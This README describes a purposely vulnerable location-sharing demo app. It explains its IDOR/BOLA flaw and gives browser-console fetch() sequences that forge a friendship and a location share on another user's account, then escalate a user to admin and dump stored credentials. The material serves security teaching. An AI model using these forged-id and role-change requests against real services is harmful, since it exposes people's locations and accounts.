# GeoTrace &mdash; IDOR/BOLA & privilege escalation demo

A tiny Life360-style location-sharing app, built in two versions on two
branches so you can flip between them live in a demo:

- **`main`** &mdash; vulnerable build, for showing the attacks
- **`fixed`** &mdash; same app, with ownership checks added, for showing the fix

Stack: Node + Express + Socket.IO on the backend, plain HTML/JS + Leaflet on
the frontend, and Postgres (Neon or Supabase) for the database. If no
database is configured, the app falls back to a local JSON file
(`server/data.json`), so the demo still runs offline.

## Setup

```
npm install
cp .env.example .env   # then paste your Neon/Supabase DATABASE_URL into .env
npm run seed           # creates the tables (server/schema.sql) + demo accounts
npm start              # http://localhost:3000
```

The startup log says which database is in use
(`using postgres database` or `using json-file database`). Skip the `.env`
step to use the JSON file.

### Database

| table             | what a row means |
|-------------------|------------------|
| `users`           | one account: `id SERIAL`, username, password, display name, role, last lat/lng, `location_on` |
| `friendships`     | `(owner_id, friend_id)`: friend_id is on owner_id's friend list |
| `location_shares` | `(owner_id, viewer_id)`: owner_id shares live location with viewer_id |

- **Neon:** create a project, copy the connection string from *Connect*
  (it ends in `?sslmode=require`) into `DATABASE_URL`.
- **Supabase:** *Project &rarr; Connect &rarr; Session pooler* connection
  string. If you get `self-signed certificate in certificate chain`, add
  `DATABASE_SSL=no-verify` to `.env`.
- `npm run seed` **drops and recreates** the three tables. Run it before each
  demo to reset to a clean state.
- User ids are `SERIAL` (1, 2, 3, &hellip;) on purpose so the IDOR is easy to
  show. Random UUIDs would make ids harder to guess but would **not** fix the
  bug. Guessing an id is the easy part; the server still has to check
  ownership. The fix on `fixed` is the ownership check, not the id format.
- `server/db.js` does no authorization at all. It is the same file on both
  branches. All the vulnerable and fixed logic lives in `server/index.js`.

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

Open two browser profiles (or one normal + one incognito) and log in as
`alice` in one and `bob` in the other to role-play victim/attacker, or just
drive the attacks with `curl`/devtools as shown below &mdash; that's actually
closer to how a real attacker would do it, since the UI itself never sends
someone else's id.

## How the app works

- Log in (`login.html`) &mdash; plain username/password check against the
  users table, no external auth provider.
- Search for friends (`search.html`) and add them.
- Your profile (`profile.html`) lists your friends and lets you toggle,
  per-friend, whether you share your live location with them. A "Start
  sharing" button uses `navigator.geolocation.watchPosition` and streams
  your coordinates over a Socket.IO room named `location-<yourId>`.
- Viewing a friend's page (`view.html?id=...`) offers a "View live location"
  button, which (if that friend has shared with you) fetches their last
  known position and joins their Socket.IO room for live updates on a
  Leaflet map.

Every one of those actions is implemented as a normal REST call that takes
the acting user's id from the **URL path or request body**, e.g.
`POST /api/users/:id/friends`, `POST /api/users/:id/share`. On `main`, two
of those routes check that *someone* is logged in, but never check that the
id in the URL matches the id of the session making the call. That's the
bug, and it's the same shape as most real-world BOLA findings: a
correctly-written feature, with one missing comparison.

Importantly, the *read* side (`GET /api/users/:id/location`, and the
Socket.IO `join-location` handler) is **not** the vulnerability on either
branch &mdash; both correctly enforce the real business rule (you must be
the owner, or be both a friend of theirs and in their `sharingWith` list)
even on `main`. A true stranger who never touches Alice's account at all
is refused, and so is Bob if he's only done one of the two steps below.
The vulnerability is narrowly that the two *write* endpoints
(`/friends`, `/share`) let an attacker forge both halves of that rule
using someone else's id, so the honest-looking check on the read side ends
up being satisfied by forged data instead of a real friendship and a real
consent click.

Other notes:
- Passwords are stored and compared in plaintext on purpose, to keep the
  demo minimal &mdash; call this out separately from the IDOR/BOLA findings,
  it's a different vulnerability class (improper credential storage) and a
  real fix would hash with bcrypt/argon2.
- Session cookies are the unsigned default from `express-session` with a
  hardcoded secret; fine for a local demo, not for anything deployed.
- The in-memory/JSON store is a stand-in for Neon Postgres; swapping it out
  doesn't touch the vulnerability or the fix, since the bug lives entirely
  in the route handlers, not the storage layer.

# Horizontal attack
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

# Vertical attack

Change Bob's role to admin
```
fetch('/api/users/2', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

Verify he can see everyone's credentials:
```
fetch('/api/admin/users?admin=true', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```

